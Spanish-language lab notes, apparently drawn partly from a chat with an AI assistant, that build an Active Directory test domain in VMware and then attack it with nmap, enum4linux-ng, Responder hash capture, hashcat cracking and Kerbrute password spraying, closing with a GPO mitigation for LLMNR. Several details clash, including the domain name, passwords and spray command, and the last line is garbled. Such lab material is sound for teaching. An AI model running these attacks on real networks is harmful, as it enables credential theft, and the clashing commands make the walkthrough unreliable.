# 1. ⚙️ Parte 1: Infraestructura y Redes en VMware

**Objetivo:** Crear el "campo de batalla" virtual.

### Máquinas Virtuales Creadas:
* `DC01`: Windows Server 2019 (El Controlador de Dominio).
* `WIN10-Cliente`: Windows 10 (Estación de trabajo 1).
* `WIN11-Cliente`: Windows 11 (Estación de trabajo 2).
* `KALI`: Kali Linux (Nuestra máquina atacante).

### Configuración de Red en VMware: 
Esta fue la parte más importante. Creamos dos redes virtuales para aislar el laboratorio y, al mismo tiempo, dar internet a nuestro atacante.

* **Red de Laboratorio (Aislada):**
    * Tipo en VMware: `Host-Only` (Solo Anfitrión) o un segmento `LAN Privado`.
    * Propósito: Conectar `DC01`, `WIN10`, `WIN11` y `KALI` entre sí.
    * Rango de IP: `192.168.100.0/24`.
* **Red de Internet (Externa):**
    * Tipo en VMware: `Bridged` (Puente).
    * Propósito: Darle a la VM de `KALI` acceso a Internet para descargar herramientas.

---

# 2. 🖥️ Parte 2: Construcción del Dominio (En DC01)

**Objetivo:** Crear el Active Directory `zafiro.local`.

### Configuración de IP Estática (DC01):
* IP: `192.168.100.10`
* Máscara: `255.255.255.0`
* DNS: `127.0.0.1` (El servidor se usa a sí mismo como DNS).

### Instalación de Roles (GUI):
* Usamos el `"Administrador del servidor"` para `Agregar roles y características`.
* Roles instalados: `"Servicios de dominio de Active Directory"` y `"Servidor DNS"`.

### Promoción a Controlador de Dominio (GUI):
* Ejecutamos la tarea `Promover este servidor a controlador de dominio`.
* Creamos un nuevo bosque llamado `zafiro.local`.

---

# 3. 👥 Parte 3: Poblar el Dominio

**Objetivo:** Añadir máquinas y usuarios para que el dominio parezca real.

### Unir Clientes (Win10 y Win11):
* Configuramos sus IPs estáticas (`...20` y `...30`).
* Configuramos su DNS para que apuntara al `DC01` (`192.168.100.10`).
* Los unimos al dominio `zafiro.local` usando las credenciales de `ZAFIRO\Administrator`.

### Crear OUs, Usuarios y Grupos (en DC01):
* Comando: `dsa.msc` (Inicia `"Usuarios y equipos de Active Directory"`).
* Acciones:
    * Creamos OUs (carpetas): `Empleados`, `Ventas`.
    * Creamos Usuarios: `j.perez` y `a.sistemas`.
    * Creamos Grupos de Seguridad: `G_Ventas` y `G_TI`.
    * Agregamos usuarios a sus grupos (ej. `j.perez` a `G_Ventas`).

### Crear una Política de Grupo (GPO):
* Comando: `gpmc.msc` (Inicia `"Administración de directivas de grupo"`).
* Acciones:
    * Creamos una GPO (`GPO_Fondo_Ventas`) y la vinculamos a la OU `Ventas`.
    * Editamos la política para forzar un fondo de pantalla (`Tapiz del escritorio`).
* Comando (en Cliente): `gpupdate /force` (Para forzar la actualización de la política).

---

# 4. ⚔️ Parte 4: Configuración de la Máquina Atacante (Kali)

**Objetivo:** Preparar a Kali con doble conectividad (Laboratorio + Internet) y solucionar los conflictos de red.

### Configuración en VMware:
* Adaptador 1 (`eth0`): Conectado a la red del Laboratorio (`Host-Only`).
* Adaptador 2 (`eth1`): Conectado a la red `Bridged` (Internet).

### Comandos de Diagnóstico y Solución de Red:
* `ip a`
    * **Qué hizo:** Mostró todas las interfaces. Vimos que `eth0` tenía nuestra IP estática (`192.168.100.100`) y `eth1` tenía una IP de nuestra red de casa (`192.168.0.13`), pero Internet no funcionaba.
* `ip route`
    * **Diagnóstico Clave:** Mostró la tabla de rutas. El problema era que teníamos dos rutas por defecto (`default via ...`), una por `eth0` y otra por `eth1`. La ruta de `eth0` (`...100.1`) era incorrecta y tenía prioridad.
* `sudo ip route del default via 192.168.100.1 dev eth0`
    * **El Arreglo Temporal:** Eliminamos manualmente la ruta por defecto incorrecta. Esto permitió que el `ping` a Internet funcionara de inmediato.
* `sudo nmtui`
    * **El Arreglo Permanente:** Abrimos la interfaz de NetworkManager para `Editar la conexión eth0`.
    * **Acción clave:** Borramos la IP (`192.168.100.1`) del campo `Gateway`. Un adaptador en una red aislada no necesita un gateway.
* `sudo systemctl restart NetworkManager`
    * **Qué hizo:** Reinició el servicio de red para aplicar los cambios de `nmtui` de forma permanente.

---

# 5. 🕵️ Parte 5: Inicio del Pentesting

**Objetivo:** Instalar herramientas y realizar la enumeración.

### Comandos de Instalación (APT):
* `sudo apt update`
    * **Qué hizo:** Sincronizó la lista de software disponible desde los repositorios de Kali (requería Internet).
* `sudo apt install enum4linux-ng`
    * **Qué hizo:** Instaló la herramienta de enumeración de Active Directory que nos faltaba.

### Comandos de Enumeración:
* `ping 192.168.100.10`
    * **Qué hizo:** Verificó la conectividad de `eth0` (Kali) al `DC01` (Servidor). Fue exitoso.
* `sudo nmap -sV -sC 192.168.100.0/24 -oN nmap_scan.txt`
    * **Qué hizo:** Escaneó toda la subred del laboratorio (`...0/24`) para descubrir hosts y servicios, detectando versiones (`-sV`) y usando scripts básicos (`-sC`).
* `enum4linux-ng -A 192.168.100.10`
    * **Qué hizo:** Inició un escaneo completo (`-A`) contra el Domain Controller para extraer listas de usuarios, grupos, políticas de contraseñas y otra información de AD.

Ahora estamos listos para analizar la salida de `enum4linux-ng` y planear el siguiente ataque, como `Responder` o `Kerbrute`.

# 🕵️ Análisis Clave de la Salida

Acabas de confirmar información vital, pero también has chocado contra las primeras (y muy comunes) defensas.

### Lo Bueno (Lo que SÍ obtuvimos):
* **Nombre de Dominio:** `grupomutual.local`
* **Nombre NetBIOS:** `GRUPOMUTUAL`
* **Hostname del DC:** `DC01`
* **FQDN del DC:** `DC01.grupomutual.local`
* **Sistema Operativo:** Windows Server 2019 (Build 17763).
* **Puertos Abiertos:** LDAP, LDAPS y SMB están todos accesibles.

### El Desafío (Lo que NO obtuvimos):
* `STATUS_ACCESS_DENIED`: Esta es la parte más importante. El servidor está configurado de forma segura para bloquear la enumeración de usuarios y grupos a través de sesiones anónimas (Null Session). Por eso, `enum4linux-ng` falló en las secciones `"Users via RPC"` y `"Groups via RPC"`.
* No tenemos una lista de usuarios. No sabemos si los usuarios son `j.perez` o `jperez` o `juan.perez`.

### La Pista Defensiva (¡Importante!):
> `SMB signing required: true`

* **Traducción:** El servidor (`DC01`) requiere que todas las comunicaciones SMB estén firmadas criptográficamente.
* **Impacto en el Ataque:** Esto impide los ataques de retransmisión (Relay) simples, como usar `ntlmrelayx.py` para capturar un hash y retransmitirlo al DC para obtener una shell. Es una medida de seguridad muy efectiva.

---

# ⚔️ Próximos Pasos: Plan de Ataque B

Nuestro plan original de "listar todos los usuarios y luego atacar" ha fallado. Debemos pivotar.

Como no podemos pedir una lista de usuarios, tenemos dos opciones:

1.  **Opción 1:** Capturar un usuario (Ataque Pasivo).
2.  **Opción 2:** Adivinar usuarios (Ataque Activo).

Te recomiendo empezar con la Opción 1.

### Opción 1: Envenenamiento LLMNR/NBT-NS (Responder)

No necesitamos una lista de usuarios si podemos engañar a un usuario ya autenticado para que nos dé su hash.

#### Instalar Responder:
```bash
# Es posible que ya venga con Kali, pero por si acaso
sudo apt update
sudo apt install responder

Ejecutar Responder:

Responder escuchará en tu interfaz eth0 (la red del laboratorio) para "envenenar" las peticiones de red.
Bash

# -I eth0: Escucha en la interfaz de tu laboratorio
# -v: Modo verboso (para que veas la acción)
sudo responder -I eth0 -v

Simular el Error del Usuario (en Win10/Win11):

    Ve a tu máquina virtual de Windows 10 o Windows 11.

    Inicia sesión como uno de tus usuarios (ej. j.perez o a.sistemas).

    Abre el Explorador de Archivos.

    En la barra de direcciones, escribe una ruta a un servidor que no exista, como \\servidor-falso o \\archivos.

    Presiona Enter.

Ver la Magia (en Kali):

    Mira tu terminal de Kali. Deberías ver a Responder entrar en acción.

    Windows 10 preguntará "¿Alguien sabe dónde está \\servidor-falso?"

    Kali (Responder) dirá "¡Soy yo! Autentícate conmigo".

    Deberías ver un hash NTLMv2 capturado en tu terminal, perteneciente al usuario con el que iniciaste sesión.

Con ese hash, podemos intentar crackearlo offline con Hashcat o John the Ripper para obtener la contraseña en texto plano.

¿Quieres que ejecutemos el ataque con Responder?

    ejecutemos el ataque con Responder

¡Perfecto! Vamos a capturar ese hash.

El plan es simple: Responder escuchará en la red del laboratorio (eth0), y nosotros provocaremos que una máquina Windows (tu Win10 o Win11) grite en la red buscando un servidor que no existe.

1. 🐍 Paso 1: Ejecutar Responder en Kali

Abre tu terminal de Kali.

    Instala Responder (si no lo hiciste antes, aunque suele venir en Kali):
    Bash

sudo apt update
sudo apt install responder

Inicia Responder: Este comando le dice a Responder que escuche (-I) solo en tu interfaz de laboratorio (eth0) y que muestre todo lo que hace (-v).
Bash

    # -I eth0: Escucha en la interfaz de tu laboratorio
    # -v: Modo verboso (para que veas la acción)
    sudo responder -I eth0 -v

    Tu terminal se quedará "escuchando". Verás una lista de los servidores que está suplantando (SMB, HTTP, DNS, etc.).

2. 🖥️ Paso 2: Simular el Error del Usuario (en Win10/Win11)

Ahora, ve a tu máquina virtual de Windows 10 (o Windows 11).

    Inicia sesión como uno de tus usuarios (ej. GRUPOMUTUAL\j.perez o GRUPOMUTUAL\a.sistemas).

    Abre el Explorador de Archivos.

    En la barra de direcciones (donde dice "Este equipo" o "Acceso rápido"), escribe una ruta a un servidor que no exista y presiona Enter.

    Prueba con esto: \\servidor-falso

    Windows intentará buscar \\servidor-falso. Como tu DNS (DC01) no lo encontrará, Windows usará los protocolos de respaldo (LLMNR y NBT-NS), gritando a toda la red: "¿Alguien ha visto a servidor-falso?"

3. 🎯 Paso 3: Capturar el Hash (en Kali)

Vuelve a mirar tu terminal de Kali donde se está ejecutando Responder.

Responder contestará a ese grito: "¡Sí, yo soy servidor-falso! Por favor, dame tus credenciales para conectarte".

Deberías ver aparecer algo como esto en la salida:

    [+] NTLMv2-SSP Hash capturado: j.perez::GRUPOMUTUAL:1122334455667788:0101000000...[largo hash]...:192.168.100.20

¡Ese es el hash NTLMv2 de tu usuario j.perez!

Hemos obtenido con éxito el primer "secreto". El siguiente paso sería tomar ese hash y usar una herramienta como Hashcat o John the Ripper para intentar "crackearlo" (adivinar la contraseña) fuera de línea.

¿Quieres que veamos cómo guardar este hash y qué comando usaríamos para crackearlo?

    continuemos

¡Excelente! Ahora tenemos un "secreto" (el hash NTLMv2) y nuestro objetivo es convertirlo en una contraseña de texto plano.

El proceso se llama "craqueo de contraseñas offline".

1. 💾 Paso 1: Guardar el Hash

Responder guarda automáticamente los hashes en su base de datos y en un archivo de registro, pero lo más fácil es copiarlo directamente de la terminal.

    En tu terminal de Kali, detén Responder (presiona Ctrl + C).

    Busca la línea que dice [+] NTLMv2-SSP Hash capturado:.

    Copia toda la línea del hash, desde el nombre de usuario hasta el final. Se verá así: j.perez::GRUPOMUTUAL:1122334455667788:0101000000...[un hash muy largo]...:192.168.100.20

    Guarda eso en un archivo. Puedes hacerlo con este comando (pega tu hash entre las comillas):
    Bash

    echo "j.perez::GRUPOMUTUAL:11...[tu_hash_largo]...20" > hash_capturado.txt

2. 🛠️ Paso 2: Preparar la Herramienta (Hashcat) y la Wordlist

Usaremos Hashcat, el estándar de la industria para el craqueo de contraseñas. El ataque consiste en "probar" millones de contraseñas por segundo contra el hash hasta encontrar una que coincida.

    Instalar Hashcat: (Suele venir en Kali, pero por si acaso)
    Bash

sudo apt install hashcat

Preparar la Wordlist (Diccionario): Necesitamos una lista de contraseñas para probar. Kali viene con la más famosa, rockyou.txt, pero está comprimida.
Bash

    # Navega al directorio de wordlists
    cd /usr/share/wordlists/

    # Descomprime rockyou.txt (si no lo has hecho antes)
    # El -k es para "keep" (conservar) el archivo .gz original
    sudo gzip -dk rockyou.txt.gz

3. 💥 Paso 3: Ejecutar el Ataque

Ahora, le decimos a Hashcat que use la lista rockyou.txt para atacar nuestro archivo hash_capturado.txt.

    Vuelve al directorio donde guardaste tu hash (ej. /home/kali).

    Ejecuta el comando:
    Bash

    hashcat -m 5600 hash_capturado.txt /usr/share/wordlists/rockyou.txt

        hashcat: El programa.

        -m 5600: Este es el modo de ataque. 5600 es el código específico para NTLMv2.

        hash_capturado.txt: El archivo que contiene el hash que queremos crackear.

        /usr/share/wordlists/rockyou.txt: El diccionario que usaremos para adivinar.

4. 🧐 El Resultado (¡Muy Importante!)

Hashcat empezará a trabajar. Ahora, hay dos escenarios:

Escenario A (El mundo real):

Si la contraseña (P@ssw0rd123!) no está en rockyou.txt (y esta contraseña casi seguro no lo está), Hashcat terminará y dirá Exhausted (Agotado). Esto significa que probó los 14 millones de contraseñas de rockyou.txt y ninguna funcionó.

Escenario B (Prueba de laboratorio):

Para demostrar que el ataque funciona, hagamos trampa. Creemos nuestra propia wordlist que sí contenga la contraseña.

    Crea una mini-lista:
    Bash

echo "P@ssw0rd1123!" > mi_lista.txt

Ahora, ejecuta Hashcat con esa lista:
Bash

    hashcat -m 5600 hash_capturado.txt mi_lista.txt

¡Ahora Hashcat encontrará la contraseña en menos de un segundo! Te mostrará una salida como:

    [HASH_LARGO]:P@ssw0rd123!

    Session..........: hashcat Status...........: Cracked ...

¡Has crackeado con éxito el hash y recuperado la contraseña P@ssw0rd123!!

🛡️ Lección Defensiva (El Sombrero Azul)

¿Cómo evitamos este ataque?

El envenenamiento LLMNR/NBT-NS es un ataque de "hombre en el medio" (MITM) que solo funciona porque esos protocolos antiguos (y ruidosos) están habilitados por defecto.

La mitigación es deshabilitarlos en todo el dominio usando una GPO (Directiva de Grupo):

    En tu DC01, abre gpmc.msc (Administración de directivas de grupo).

    Crea una nueva GPO (ej. "Deshabilitar LLMNR") y vincúlala a la raíz de tu dominio (grupomutual.local).

    Edita la GPO y navega a: Configuración del equipo > Directivas > Plantillas administrativas > Red > Cliente DNS

    Busca la directiva "Desactivar resolución de nombres de multidifusión" (Turn off multicast name resolution).

    Ponla en Habilitada.

Una vez que las máquinas cliente (Win10/Win11) apliquen esta política (gpupdate /force), dejarán de "gritar" en la red y tu ataque de Responder ya no funcionará.

Recuerda que `enum4linux-ng` falló con `STATUS_ACCESS_DENIED`. No pudimos obtener una lista de usuarios. El ataque `Responder` funcionó porque un usuario (`j.perez`) ya estaba dentro de una máquina y cometió un error.

¿Qué pasa si no podemos esperar a que alguien cometa un error?

Tenemos que adivinar los usuarios.

## La Herramienta: Kerbrute

No podemos usar herramientas ruidosas como `Hydra` para adivinar contraseñas contra Kerberos (puerto 88). Si fallamos 5 veces (o lo que diga la política del dominio), bloquearemos la cuenta.

Usaremos `Kerbrute`, una herramienta diseñada para ser sigilosa. Puede hacer dos cosas:

* Validar usuarios: Comprueba si un nombre de usuario existe en el dominio sin autenticarse (no bloquea la cuenta).
* Password Spray: Prueba una sola contraseña contra una lista de muchos usuarios. Esto evita los bloqueos, ya que solo es un intento fallido por cuenta.

## 1. 🛠️ Paso 1: Instalar Kerbrute

Es probable que no venga instalado por defecto.

```bash
# Actualiza e instala Kerbrute
https://github.com/ropnop/kerbrute/releases/tag/v1.0.3
chmod 777 kerbrute_linux_amd64 

2. 🕵️ Paso 2: Crear una Lista de Usuarios Potencial

No tenemos una lista, así que vamos a crear una basada en suposiciones. Sabemos por la configuración de nuestro laboratorio que el formato es inicial.apellido (como j.perez).

    Crea un archivo de texto con tus suposiciones:
    Bash

    # Creamos un archivo con usuarios potenciales
    nano usuarios_potenciales.txt

    Dentro de nano, pega una lista de usuarios comunes y los que ya conocemos.

    administrator
    admin
    j.perez
    a.sistemas
    ventas
    soporte
    it
    sql_svc
    backup

    Guarda y cierra (Ctrl+O, Enter, Ctrl+X).

3. 👤 Paso 3: Validar Usuarios (User Enumeration)

Ahora, usaremos Kerbrute para ver cuáles de esos nombres de usuario realmente existen en el dominio.



Bash

# -d: Dominio
# --dc: Controlador de Dominio (hostname o IP)
# userenum: El modo de ataque
# usuarios_potenciales.txt: Nuestra lista de suposiciones
./kerbrute_linux_amd64 userenum -d grupomutual.local --dc 192.168.100.10 usuarios_potenciales.txt 

Salida Esperada: Kerbrute probará cada usuario y te mostrará cuáles son válidos:

[*] Valid users:
[+] administrator@grupomutual.local
[+] j.perez@grupomutual.local
[+] a.sistemas@grupomutual.local

¡Ahora sí tenemos una lista de objetivos confirmados!

4. 💥 Paso 4: El Ataque de Pulverización

Ahora probaremos una contraseña débil (pero muy común en entornos corporativos) contra todos los usuarios válidos que encontramos.

    Crea tu lista de usuarios válidos (basada en la salida anterior):
    Bash

    nano usuarios_validos.txt

Pega dentro:

administrator
j.perez
a.sistemas

Guarda y cierra.

    Ejecuta el ataque. Vamos a probar la contraseña P@ssw0rd123!:
    Bash

    # passwordspray: El modo de ataque
    # usuarios_validos.txt: Nuestra lista de objetivos
    # 'P@ssw0rd123!': La contraseña única que vamos a probar
    ./kerbrute_linux_amd64 passwordspray -d grupomutual.local --dc 192.168.100.10 usuarios_validos.txt 'Abc.1234' 

Salida Exitosa: Kerbrute intentará esa contraseña contra cada usuario y te reportará los éxitos:

[+] VALID LOGIN: j.perez@grupomutual.local:P@ssw0rd123!
[+] VALID LOGIN: a.sistemas@grupomutual.local:P@ssw0rd1Message 123!